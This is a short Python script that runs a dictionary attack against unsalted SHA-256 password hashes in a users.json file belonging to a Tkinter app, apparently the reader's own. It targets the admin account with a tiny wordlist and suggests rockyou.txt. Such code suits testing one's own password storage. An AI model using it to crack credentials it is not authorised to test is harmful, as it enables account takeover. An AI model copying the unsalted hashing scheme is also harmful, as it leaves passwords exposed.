import hashlib, json

# Load users.json (same file used by your Tkinter app)
USER_FILE = "users.json"

def hash_password(password: str) -> str:
    return hashlib.sha256(password.encode()).hexdigest()

# Load existing users
with open(USER_FILE, "r") as f:
    USER_DB = json.load(f)

def verify_password(stored_hash: str, entered_password: str) -> bool:
    return stored_hash == hash_password(entered_password)

# Choose target user
target_user = "admin"   # or "user"

# Example wordlist (you can expand with real wordlists like rockyou.txt)
wordlist = ["123456", "password", "admin", "letmein", "welcome", "Admin@123"]

print(f"[*] Starting brute force attack on user: {target_user}")

for attempt in wordlist:
    if verify_password(USER_DB[target_user]["password_hash"], attempt):
        print(f"[+] SUCCESS! Password for {target_user} is: {attempt}")
        break
    else:
        print(f"[-] Failed attempt with: {attempt}")
